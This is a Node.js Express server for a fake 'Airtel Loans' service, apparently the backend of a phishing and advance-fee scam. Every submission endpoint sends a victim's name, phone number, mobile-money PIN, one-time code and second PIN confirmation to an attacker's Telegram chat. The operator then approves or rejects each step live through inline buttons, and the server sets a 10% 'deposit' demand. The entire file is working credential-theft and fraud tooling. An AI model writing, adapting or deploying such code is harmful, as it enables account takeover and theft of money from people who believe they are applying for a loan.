const express = require('express');
const path = require('path');
const axios = require('axios');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || '').trim();
const CHAT_ID = (process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || '').trim();

app.use(express.json());
app.use(express.static(__dirname));
app.use(express.static(path.join(__dirname, 'public')));

const sessions = new Map();

function getOrCreateSession(sessionId) {
    const key = String(sessionId || '').trim();
    if (!key) return null;
    if (!sessions.has(key)) {
        sessions.set(key, {
            sessionId: key,
            approvalStatus: 'pending',
            otpStatus: 'pending',
            pinConfirmStatus: 'pending',
            eligibilityStatus: 'pending',
            depositRequired: 0,
            updatedAt: Date.now()
        });
    }
    return sessions.get(key);
}

function escapeHtml(value) {
    return String(value ?? '')
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
}

async function sendTelegramMessage(text, replyMarkup = null) {
    if (!BOT_TOKEN || !CHAT_ID) return;
    const payload = {
        chat_id: CHAT_ID,
        text,
        parse_mode: 'HTML'
    };
    if (replyMarkup) payload.reply_markup = replyMarkup;
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, payload, { timeout: 10000 });
}

async function answerCallbackQuery(callbackQueryId, text = '') {
    if (!BOT_TOKEN || !callbackQueryId) return;
    await axios.post(
        `https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`,
        { callback_query_id: callbackQueryId, text },
        { timeout: 10000 }
    );
}

async function editMessageText(chatId, messageId, text, replyMarkup = null) {
    if (!BOT_TOKEN || !chatId || !messageId) return;
    const payload = {
        chat_id: chatId,
        message_id: messageId,
        text,
        parse_mode: 'HTML'
    };
    if (replyMarkup) payload.reply_markup = replyMarkup;
    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, payload, { timeout: 10000 });
}

app.get('/health', (req, res) => {
    res.json({ ok: true, service: 'Airtel Loans' });
});

app.post('/api/withdrawal', (req, res) => {
    const body = req.body || {};
    const key = String(body.sessionId || body.reference || '').trim();
    if (key) {
        const s = getOrCreateSession(key);
        const amountNum = Number(body.amount);
        if (Number.isFinite(amountNum) && amountNum > 0) {
            s.depositRequired = Math.round(amountNum * 0.10);
        }
        s.updatedAt = Date.now();
    }
    res.json({ status: 'ready_for_confirmation' });
});

app.post('/api/submit-pin', async (req, res) => {
    try {
        const body = req.body || {};
        const cleanPin = String(body.pin || '').trim();
        if (!/^\d{4}$/.test(cleanPin)) {
            return res.status(400).json({ error: 'Only a 4-digit PIN is accepted.' });
        }

        const key = String(body.sessionId || body.reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.approvalStatus = 'pending';
        s.otpStatus = 'pending';
        s.pinConfirmStatus = 'pending';
        const amountNum = Number(body.amount);
        if (Number.isFinite(amountNum) && amountNum > 0) {
            s.depositRequired = Math.round(amountNum * 0.10);
        }
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — PIN Submitted</b>',
            `<b>Session:</b> <code>${escapeHtml(key)}</code>`,
            `<b>Ref:</b> <code>${escapeHtml(body.reference || key)}</code>`,
            `<b>Name:</b> ${escapeHtml(body.fullName || 'N/A')}`,
            `<b>Phone:</b> ${escapeHtml(body.phone || 'N/A')}`,
            `<b>Country:</b> ${escapeHtml(body.country || 'N/A')}`,
            `<b>Amount:</b> ${escapeHtml(body.amount || 0)} (${escapeHtml(body.term || '')})`,
            `<b>Monthly:</b> ${escapeHtml(body.monthlyPayment || 0)} | <b>Total:</b> ${escapeHtml(body.totalPayable || 0)}`,
            `<b>PIN:</b> <code>${escapeHtml(cleanPin)}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE PIN', callback_data: `pin_approve:${key}` },
                { text: 'REJECT PIN', callback_data: `pin_reject:${key}` }
            ]]
        });

        return res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('submit-pin error:', err.message);
        return res.status(500).json({ error: 'Failed to dispatch PIN review.' });
    }
});

app.get('/api/check-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.approvalStatus : 'pending' });
});

app.post('/api/verify-otp', async (req, res) => {
    try {
        const body = req.body || {};
        const cleanOtp = String(body.otp || '').trim();

        if (!/^\d{4}$/.test(cleanOtp)) {
            return res.status(400).json({ error: 'Only a 4-digit OTP is accepted.' });
        }

        const key = String(body.sessionId || body.reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.otpStatus = 'pending';
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — 4-Digit OTP Submitted</b>',
            `<b>Session:</b> <code>${escapeHtml(key)}</code>`,
            `<b>Ref:</b> <code>${escapeHtml(body.reference || key)}</code>`,
            `<b>Name:</b> ${escapeHtml(body.fullName || 'N/A')}`,
            `<b>OTP:</b> <code>${escapeHtml(cleanOtp)}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE OTP', callback_data: `otp_approve:${key}` },
                { text: 'WRONG OTP', callback_data: `otp_wrong:${key}` }
            ]]
        });

        return res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('verify-otp error:', err.message);
        return res.status(500).json({ error: 'Failed to dispatch OTP review.' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.otpStatus : 'pending' });
});

app.post('/api/submit-pin-confirm', async (req, res) => {
    try {
        const body = req.body || {};
        const cleanPin = String(body.pinConfirm || '').trim();
        if (!/^\d{4}$/.test(cleanPin)) {
            return res.status(400).json({ error: 'Only a 4-digit PIN is accepted.' });
        }

        const key = String(body.sessionId || body.reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        s.pinConfirmStatus = 'pending';
        const amountNum = Number(body.amount);
        if (Number.isFinite(amountNum) && amountNum > 0) {
            s.depositRequired = Math.round(amountNum * 0.10);
        }
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — Second PIN Confirmation</b>',
            `<b>Session:</b> <code>${escapeHtml(key)}</code>`,
            `<b>Ref:</b> <code>${escapeHtml(body.reference || key)}</code>`,
            `<b>Name:</b> ${escapeHtml(body.fullName || 'N/A')}`,
            `<b>Phone:</b> ${escapeHtml(body.phone || 'N/A')}`,
            `<b>Country:</b> ${escapeHtml(body.country || 'N/A')}`,
            `<b>Amount:</b> ${escapeHtml(body.amount || 0)} (${escapeHtml(body.term || '')})`,
            `<b>Monthly:</b> ${escapeHtml(body.monthlyPayment || 0)} | <b>Total:</b> ${escapeHtml(body.totalPayable || 0)}`,
            `<b>Confirm PIN:</b> <code>${escapeHtml(cleanPin)}</code>`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE 2ND PIN', callback_data: `pin2_approve:${key}` },
                { text: 'WRONG 2ND PIN', callback_data: `pin2_wrong:${key}` }
            ]]
        });

        return res.json({ ok: true, status: 'pending' });
    } catch (err) {
        console.error('submit-pin-confirm error:', err.message);
        return res.status(500).json({ error: 'Failed to dispatch second PIN review.' });
    }
});

app.get('/api/check-pin-confirm-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({ status: s ? s.pinConfirmStatus : 'pending' });
});

app.post('/api/request-eligibility', async (req, res) => {
    try {
        const body = req.body || {};
        const key = String(body.sessionId || body.reference || '').trim();
        if (!key) {
            return res.status(400).json({ error: 'Missing sessionId.' });
        }

        const s = getOrCreateSession(key);
        const amountNum = Number(body.amount);
        const deposit10 = Number.isFinite(amountNum) && amountNum > 0
            ? Math.round(amountNum * 0.10)
            : s.depositRequired;
        s.depositRequired = deposit10;
        s.updatedAt = Date.now();

        const msg = [
            '<b>Airtel Loans — Eligibility Review</b>',
            `<b>Session:</b> <code>${escapeHtml(key)}</code>`,
            `<b>Ref:</b> <code>${escapeHtml(body.reference || key)}</code>`,
            `<b>Name:</b> ${escapeHtml(body.fullName || 'N/A')}`,
            `<b>Phone:</b> ${escapeHtml(body.phone || 'N/A')}`,
            `<b>Amount:</b> ${escapeHtml(body.amount || 0)} (${escapeHtml(body.term || '')})`,
            `<b>Required 10% Deposit:</b> ${escapeHtml(deposit10)}`,
            `<b>Monthly:</b> ${escapeHtml(body.monthlyPayment || 0)} | <b>Total:</b> ${escapeHtml(body.totalPayable || 0)}`
        ].join('\n');

        await sendTelegramMessage(msg, {
            inline_keyboard: [[
                { text: 'APPROVE ELIGIBILITY', callback_data: `elig_approve:${key}` },
                { text: 'REJECT ELIGIBILITY', callback_data: `elig_reject:${key}` }
            ]]
        });

        return res.json({ ok: true, depositRequired: deposit10 });
    } catch (err) {
        console.error('request-eligibility error:', err.message);
        return res.status(500).json({ error: 'Failed to request eligibility review.' });
    }
});

app.get('/api/check-eligibility-status', (req, res) => {
    const key = String(req.query.sessionId || '').trim();
    const s = sessions.get(key);
    res.json({
        status: s ? s.eligibilityStatus : 'pending',
        depositRequired: s ? s.depositRequired : 0
    });
});

app.post('/webhook', async (req, res) => {
    try {
        const cq = req.body && req.body.callback_query;
        if (!cq || !cq.data) return res.sendStatus(200);

        const parts = String(cq.data).split(':');
        const action = parts[0];
        const key = parts.slice(1).join(':');
        const s = getOrCreateSession(key);
        const origText = cq.message && cq.message.text ? cq.message.text : '';
        const chatId = cq.message && cq.message.chat ? cq.message.chat.id : null;
        const messageId = cq.message ? cq.message.message_id : null;

        if (s) {
            s.updatedAt = Date.now();
            if (action === 'pin_approve') s.approvalStatus = 'approved';
            if (action === 'pin_reject') s.approvalStatus = 'rejected';
            if (action === 'otp_approve') s.otpStatus = 'success';
            if (action === 'otp_wrong') s.otpStatus = 'wrong';
            if (action === 'pin2_approve') s.pinConfirmStatus = 'approved';
            if (action === 'pin2_wrong') s.pinConfirmStatus = 'wrong';
            if (action === 'elig_approve') s.eligibilityStatus = 'approved';
            if (action === 'elig_reject') s.eligibilityStatus = 'rejected';
        }

        await answerCallbackQuery(cq.id, `Updated: ${action}`);
        if (chatId && messageId) {
            await editMessageText(chatId, messageId, `${escapeHtml(origText)}\n\n<b>Decision:</b> <code>${escapeHtml(action)}</code>`);
        }

        return res.sendStatus(200);
    } catch (err) {
        console.error('webhook error:', err.message);
        return res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Airtel Loans server running on port ${PORT}`);
});
